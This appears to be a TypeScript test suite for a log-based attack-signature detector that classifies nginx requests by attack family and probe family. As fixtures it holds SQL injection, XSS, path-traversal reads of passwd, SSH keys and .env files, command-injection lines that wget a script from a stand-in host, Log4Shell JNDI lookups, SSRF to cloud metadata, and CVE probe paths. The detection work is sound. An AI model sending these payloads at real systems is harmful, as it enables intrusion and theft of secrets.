import { describe, expect, it } from 'vitest';
import { detectAttackSignatures } from '../attack-signature.detector';
import { parseNginxAccessLine } from '../../parsers/nginx-access-log.parser';
import { KNOWN_CVE_PATHS } from '../../signatures/known-cve-paths.constants';
import { MAX_MATCHED_LENGTH, normaliseRequestText } from '../../signatures/normalise';
import { PROBE_FAMILY_RULES, probeFamilyOf } from '../../signatures/probe-family';
import { SIGNATURE_FAMILIES } from '../../signatures/signature-families.constants';
import type { AttackCategory } from '../../signatures/signature.types';
import type { DetectorFinding } from '../../types';

const BROWSER =
  'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36';

interface Evidence {
  categories: AttackCategory[];
  matches: { category: AttackCategory; part: string; weak: boolean }[];
  scanner?: string;
  probeFamily?: { id: string; name: string; cves: string[] };
}

function detect(
  path: string,
  { userAgent = BROWSER, referer = '-', status = 200 } = {},
): DetectorFinding | null {
  const line = parseNginxAccessLine(
    `192.0.2.7 - - [05/Dec/2026:13:45:01 +0000] "GET ${path} HTTP/1.1" ${status} 1 "${referer}" "${userAgent}" crawler= verdict=none`,
  );
  if (line === null) throw new Error('the test line did not parse');
  return detectAttackSignatures(line);
}

const evidenceOf = (finding: DetectorFinding | null): Evidence | undefined =>
  finding?.evidence as Evidence | undefined;

const categoriesOf = (finding: DetectorFinding | null): AttackCategory[] =>
  evidenceOf(finding)?.categories ?? [];

describe('detectAttackSignatures', () => {
  it('returns null for a benign request', () => {
    expect(detect('/api/v1/health')).toBeNull();
  });

  it('flags a single SQLi signature as suspicious', () => {
    const finding = detect("/api/v1/threads?id=1' OR '1'='1");
    expect(finding?.severity).toBe('suspicious');
    expect(finding?.kind).toBe('attack-signature');
    expect(categoriesOf(finding)).toContain('sqli');
  });

  it('flags a single XSS signature as suspicious', () => {
    const finding = detect('/api/v1/search?q=%3Cscript%3Ealert(1)%3C/script%3E');
    expect(finding?.severity).toBe('suspicious');
    expect(categoriesOf(finding)).toContain('xss');
  });

  it('flags a single path-traversal signature as suspicious', () => {
    const finding = detect('/api/v1/files/download?path=..%2f..%2f..%2fetc%2fpasswd', {
      status: 404,
    });
    expect(finding?.severity).toBe('suspicious');
    expect(categoriesOf(finding)).toContain('path-traversal');
  });

  it('escalates to confirmed-threat when two distinct categories match the same request', () => {
    const finding = detect("/api/v1/x?path=a&q=' UNION SELECT 1,2,3&n[$ne]=1");
    expect(finding?.severity).toBe('confirmed-threat');
    expect(categoriesOf(finding)).toEqual(['sqli', 'nosql']);
  });
});

const MATCHING: readonly (readonly [AttackCategory, string])[] = [
  ['sqli', '/api/v1/x?id=1+UNION+SELECT+password+FROM+users'],
  ['sqli', '/api/v1/x?id=1+or+1=1'],
  ['xss', '/en/search?q=%3Cimg%20src=x%20onerror=alert(1)%3E'],
  ['path-traversal', '/static/%252e%252e%252f%252e%252e%252fetc%252fpasswd'],
  ['path-traversal', '/static/%c0%ae%c0%ae%c0%af%c0%ae%c0%ae%c0%afboot'],
  ['path-traversal', '/static/..%5c..%5cwindows'],
  ['path-traversal', '/etc//passwd'],
  ['command-injection', '/api/v1/x?host=a;cat%20/tmp/x'],
  ['command-injection', '/api/v1/x?host=a%7Cwhoami'],
  ['command-injection', '/api/v1/x?host=$(id)'],
  ['command-injection', '/api/v1/x?cmd=;wget+http://example.test/a.sh'],
  ['ssrf', '/api/v1/x?url=http://169.254.169.254/latest/meta-data/'],
  ['ssrf', '/api/v1/x?url=http%3A%2F%2Fmetadata.google.internal%2F'],
  ['ssrf', '/api/v1/x?url=http://127.0.0.1:6379/'],
  ['ssrf', '/api/v1/x?next=gopher://example.test/_x'],
  ['jndi', '/api/v1/x?q=$%7Bjndi:ldap://example.test/a%7D'],
  ['jndi', '/api/v1/x?q=${${lower:j}ndi:ldap://example.test/a}'],
  ['jndi', '/api/v1/x?q=%2524%257Bjndi%253Armi%253A%252F%252Fexample.test%257D'],
  ['template-injection', '/api/v1/x?name={{7*7}}'],
  ['template-injection', "/api/v1/x?name={{''.__class__.__mro__}}"],
  ['php-wrapper', '/index?file=php://filter/convert.base64-encode/resource=index'],
  ['php-wrapper', '/index?page=http://example.test/shell.txt'],
  ['nosql', '/api/v1/x?username[$ne]=admin'],
  ['nosql', '/api/v1/x?filter=%7B%22%24where%22%3A%221%22%7D'],
  ['crlf', '/api/v1/x?next=%0d%0aSet-Cookie:%20a=b'],
  ['prototype-pollution', '/api/v1/x?__proto__[admin]=1'],
  ['prototype-pollution', '/api/v1/x?constructor[prototype][admin]=1'],
  ['known-cve', '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php'],
  ['known-cve', '/_ignition/execute-solution'],
];

/** Ordinary traffic of this application, and text that only looks like each family. */
const NEAR_MISSES: readonly string[] = [
  '/',
  '/en/chat/clx123abc',
  '/ar/pricing?currency=egp',
  '/_next/static/chunks/app/%5Blocale%5D/(portal)/admin/page-9f2c.js',
  '/_next/image?url=%2F_next%2Fstatic%2Fmedia%2Flogo.png&w=640&q=75',
  '/_next/data/build/en/blog/union-station.json',
  '/api/v1/auth/oauth/google/callback?state=a1b2&code=4%2F0AbCd-ef&scope=email+profile+https://www.googleapis.com/auth/userinfo.email+openid&prompt=consent',
  '/oauth/authorize?client_id=x&redirect_uri=http://127.0.0.1:53682/callback&response_type=code',
  '/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A3000%2Fcallback',
  '/api/v1/chat-threads?page=2&limit=20&sort=createdAt&filter[name]=report',
  '/api/v1/models?fields=name|id|provider',
  '/.well-known/security.txt',
  // sqli
  '/en/blog/select-the-best-model-from-the-list',
  '/api/v1/search?q=trade+union+news',
  // xss
  '/api/v1/search?q=javascript+tutorial&version=3',
  // path traversal
  '/en/docs/v1..v2/changes',
  '/api/v1/search?q=wait...+what',
  // command injection
  '/api/v1/search?q=cats+%7C+dogs&cat=1&id=5',
  '/api/v1/search?q=salt%26%26pepper;curly',
  // ssrf
  '/api/v1/preview?url=https://example.com/article',
  '/api/v1/search?q=localhost+setup',
  // jndi
  '/api/v1/search?q=%24%7Bprice%7D+jndi',
  // template injection
  '/api/v1/search?q=%7B%7Bname%7D%7D+7*7',
  // php wrapper
  '/api/v1/search?q=php+filter&page=3',
  // nosql
  '/api/v1/search?q=cost+$ne+value&tags[0]=a',
  // crlf
  '/api/v1/share?body=hello%0d%0aworld%0d%0aLocation%20is%20Cairo',
  // prototype pollution
  '/en/blog/javascript-prototype-chain?q=what+is+__proto__',
  '/api/v1/search?q=constructor+prototype',
  // known CVE paths
  '/api/v1/files/phpunit-report',
  '/en/docs/actuators',
];

describe('signature families', () => {
  it.each(MATCHING)('finds %s in %s', (category, path) => {
    expect(categoriesOf(detect(path))).toContain(category);
  });

  it.each(NEAR_MISSES)('leaves %s alone', (path) => {
    expect(detect(path, { referer: 'http://localhost:3000/en/chat' })).toBeNull();
  });

  it('has a matching case for every family', () => {
    const covered = new Set(MATCHING.map(([category]) => category));
    expect(SIGNATURE_FAMILIES.filter((family) => !covered.has(family.category))).toEqual([]);
  });

  it('finds Shellshock and Log4Shell in a user agent', () => {
    expect(categoriesOf(detect('/', { userAgent: '() { :; }; /bin/bash -c id' }))).toContain(
      'command-injection',
    );
    expect(categoriesOf(detect('/', { userAgent: '${jndi:ldap://example.test/a}' }))).toContain(
      'jndi',
    );
  });

  it('reads the \\xHH escapes nginx writes into its log', () => {
    expect(categoriesOf(detect('/', { referer: '\\x3Cscript\\x3Ealert(1)' }))).toContain('xss');
  });
});

/** One `../` in a query is a relative link or a search for one; the rest below is not. */
describe('traversal in a query', () => {
  it.each([
    '/en?q=..%2Fdocs',
    '/en?q=..%5Cdocs',
    '/en?q=../docs',
    '/en?next=..%2Fpricing&tab=2',
    '/en?q=..%2F.environment',
    '/en?q=..%2Fa&r=b',
    // A developer searching for an import path.
    '/en?q=..%2F..%2Futils%2Fhelpers',
    '/en?search=../../docs',
    '/en?query=..%2Fa%2F..%2Fb',
  ])('leaves %s alone', (path) => {
    expect(detect(path)).toBeNull();
  });

  it('leaves the same text in a referer alone', () => {
    expect(detect('/en', { referer: 'https://claw.local/en?q=..%2Fdocs' })).toBeNull();
  });

  it.each([
    '/en?f=..%2F..%2Fdocs',
    '/en?f=../../docs',
    '/en?f=..%2Fa%2F..%2Fb',
    '/en?f=../a/../b',
    '/en?q=../../../docs',
    '/en?q=..%2F..%2Fetc%2Fhosts',
    '/en?f=..%2Fetc%2Fpasswd',
    '/en?f=..%2Fetc%2Fhosts',
    '/en?f=../.env',
    '/en?f=..%2F.git%2Fconfig',
    '/en?f=..%2F.ssh%2Fid_rsa',
    '/en?f=..%5Cwindows%5Csystem.ini',
    '/en?f=..%2Fweb.config',
    '/en?f=..%252Fdocs',
    '/en?f=%2e%2e%2fdocs',
    '/en?f=/proc/self/environ',
    '/..%2Fdocs',
    '/static/..%5Cdocs',
  ])('still finds %s', (path) => {
    expect(categoriesOf(detect(path))).toContain('path-traversal');
  });
});

/** `select ... from` is English too: it counts only with something SQL would have around it. */
describe('select ... from', () => {
  it.each([
    '/en?q=select%20a%20plan%20from%20the%20list',
    '/en?q=how+to+select+rows+from+a+table',
    '/en?q=select+your+country+from+the+menu,+then+save',
    '/en?q=select+a+photo+from+mom%27s+phone',
    '/en?q=select+a+plan+from+the+list+where+possible',
    '/en?q=I%27d+like+to+select+one+from+these',
  ])('leaves %s alone', (path) => {
    expect(detect(path)).toBeNull();
  });

  it.each([
    '/api/v1/x?q=select+*+from+users',
    '/api/v1/x?q=select*from+users',
    '/api/v1/x?q=select+username,password+from+users',
    '/api/v1/x?q=select%2F**%2Fpassword%2F**%2Ffrom%2F**%2Fusers',
    '/api/v1/x?q=select+password+from%2F**%2Fusers',
    '/api/v1/x?q=1;select+password+from+users',
    '/api/v1/x?q=1%27+select+password+from+users',
    '/api/v1/x?q=(select+password+from+users)',
    '/api/v1/x?q=select+password+from+users+where+id%3D1',
    '/api/v1/x?q=select+password+from+users+limit+1',
    '/api/v1/x?q=select+password+from+users--+-',
    '/api/v1/x?q=select+password+from+users;',
    '/api/v1/x?q=select+table_name+from+information_schema.tables',
    '/api/v1/x?q=select+version()+from+dual',
    '/api/v1/x?q=select+@@version+from+t',
    '/api/v1/x?q=select+%27a%27+from+t',
  ])('finds %s', (path) => {
    expect(categoriesOf(detect(path))).toContain('sqli');
  });
});

describe('the false-positive guard', () => {
  it('says which part matched', () => {
    const finding = detect('/en/search?q=%3Cscript%3E');
    expect(evidenceOf(finding)?.matches).toEqual([
      expect.objectContaining({ category: 'xss', part: 'query', weak: false }),
    ]);
  });

  it('never confirms a threat from weak SQL and XSS words in a query', () => {
    const finding = detect('/en/search?q=select+name,id+from+models+onload%3Dtrue');
    expect(categoriesOf(finding)).toEqual(['sqli', 'xss']);
    expect(evidenceOf(finding)?.matches.every((match) => match.weak)).toBe(true);
    expect(finding?.severity).toBe('suspicious');
  });

  it('does not let one weak query match confirm a second family', () => {
    const finding = detect('/en/search?q=document.cookie&n[$ne]=1');
    expect(finding?.severity).toBe('suspicious');
  });

  it('still confirms two strong families in a query', () => {
    expect(detect('/en/search?q=%3Cscript%3E+union+select+1')?.severity).toBe('confirmed-threat');
  });
});

describe('normalising', () => {
  it.each([
    ['%2E%2E%2F', '../'],
    ['%252e%252e%252f', '../'],
    ['%25252e', '.'],
    ['%c0%ae%c0%ae%c0%af', '../'],
    ['%u002e%u002e%u2f', '..%u2f'],
    ['..\\..\\\\x', '../../x'],
    ['A///B', 'a/b'],
    ['FILE:////etc', 'file://etc'],
    ['pas%00swd', 'passwd'],
    ['100%', '100%'],
  ])('reads %s as %s', (typed, expected) => {
    expect(normaliseRequestText(typed)).toBe(expected);
  });

  it('stops after three rounds of decoding', () => {
    expect(normaliseRequestText('%2525252e')).toBe('%2e');
  });
});

describe('scanner tag', () => {
  it('names the tool and changes nothing else', () => {
    const plain = detect('/@fs/etc/passwd');
    const tagged = detect('/@fs/etc/passwd', { userAgent: 'sqlmap/1.8#stable' });
    expect(evidenceOf(tagged)?.scanner).toBe('sqlmap');
    expect(tagged?.severity).toBe(plain?.severity);
    expect(tagged?.kind).toBe(plain?.kind);
  });

  it('is absent for a browser', () => {
    expect(evidenceOf(detect('/@fs/etc/passwd'))?.scanner).toBeUndefined();
  });
});

describe('probe families', () => {
  it.each([
    ['/@fs/etc/passwd?raw??', 'vite-fs-read'],
    ['/%40fs/etc/passwd', 'vite-fs-read'],
    ['/..%2F..%2F..%2Fetc%2Fpasswd', 'generic-lfi'],
    ['/download?f=../../etc/passwd', 'generic-lfi'],
    ['/.env', 'env-file-hunt'],
    ['/api/.env.production?x=1', 'env-file-hunt'],
    ['/wp-login.php', 'wordpress'],
    ['//xmlrpc.php', 'wordpress'],
    ['/actuator/env', 'spring-actuator'],
    ['/actuator/gateway/routes', 'spring-cloud-gateway'],
    ['/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', 'phpunit-eval-stdin'],
    ['/cgi-bin/.%2e/%2e%2e/bin/sh', 'apache-path-traversal'],
    ['/mgmt/tm/util/bash', 'f5-icontrol-rest'],
    ['/GponForm/diag_Form?images/', 'gpon-router'],
    ['/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php', 'wp-file-manager'],
    ['/autodiscover/autodiscover.json?@evil.test/mapi', 'exchange-proxyshell'],
    ['/_ignition/execute-solution', 'laravel-ignition'],
  ])('tags %s as %s', (path, id) => {
    expect(probeFamilyOf(path)?.id).toBe(id);
  });

  it.each(NEAR_MISSES)('does not tag %s', (path) => {
    expect(probeFamilyOf(path)).toBeNull();
  });

  it('puts the name and CVE ids in the evidence', () => {
    expect(evidenceOf(detect('/@fs/etc/passwd', { status: 404 }))?.probeFamily).toEqual({
      id: 'vite-fs-read',
      name: 'Vite dev-server file read',
      cves: ['CVE-2025-30208', 'CVE-2025-31125', 'CVE-2025-31486'],
    });
  });

  it('has unique ids and well-formed CVE ids', () => {
    const ids = PROBE_FAMILY_RULES.map((rule) => rule.id);
    expect(new Set(ids).size).toBe(ids.length);
    for (const rule of PROBE_FAMILY_RULES) {
      for (const cve of rule.cves) expect(cve).toMatch(/^CVE-\d{4}-\d{4,7}$/);
    }
    expect(KNOWN_CVE_PATHS.every((entry) => entry.cves.length > 0)).toBe(true);
  });
});

/** Each is the start of some pattern, repeated until the length cap: what makes a bad regex backtrack. */
const HOSTILE_UNITS: readonly string[] = [
  ' ',
  '/',
  '.',
  '%',
  '%25',
  '../',
  "' ",
  'or ',
  'select ',
  'select a,',
  'select * ',
  'select( from a ',
  '(select from ',
  '../a',
  'union ',
  'sleep( ',
  '<img ',
  'onload ',
  '; ',
  '| ',
  '$(id ',
  '`cat ',
  '() { ',
  '${',
  '${a:',
  '{{',
  '{{ 1',
  '?url=http://',
  '?page=http://a',
  '__proto__ ',
  '{ "',
  '\n ',
  '/phpunit/a/',
  '/.env',
  'union( ',
  'union/**/',
  '/*!',
  'or 1=1 ',
  "' or '",
  '?id=a',
  'order by 1 ',
  '<a on',
  '<object data=',
  'javascript:a',
  'onfocus=',
  '?file=/',
  '?url=http://1',
  '?q=../',
  ';delete from a',
  ';sleep 1',
  '1;',
  '\n ',
  '\\x',
];

describe('regular expressions on hostile input', () => {
  const patterns = [
    ...SIGNATURE_FAMILIES.flatMap((family) => [
      ...family.patterns,
      ...(family.pathPatterns ?? []),
      ...(family.outsideSearchPatterns ?? []),
      ...(family.weakPatterns ?? []),
    ]),
    ...PROBE_FAMILY_RULES.map((rule) => rule.pattern),
  ];
  const inputs = HOSTILE_UNITS.map((unit) =>
    unit.repeat(Math.ceil(MAX_MATCHED_LENGTH / unit.length)).slice(0, MAX_MATCHED_LENGTH),
  );

  it('answers every pattern quickly', () => {
    const started = performance.now();
    const slow: string[] = [];
    for (const pattern of patterns) {
      for (const input of inputs) {
        const before = performance.now();
        pattern.test(`${input}!`);
        if (performance.now() - before > 100) slow.push(pattern.source);
      }
    }
    expect(slow).toEqual([]);
    expect(performance.now() - started).toBeLessThan(5_000);
  });

  it('normalises and scans a very long hostile request quickly', () => {
    const started = performance.now();
    for (const unit of ['%25', '/', '\\x', '%c0%ae', '${', '<img ']) {
      const long = unit.repeat(20_000);
      detect(`/${long}?q=${long}`, { userAgent: long, referer: long });
    }
    expect(performance.now() - started).toBeLessThan(5_000);
  });
});
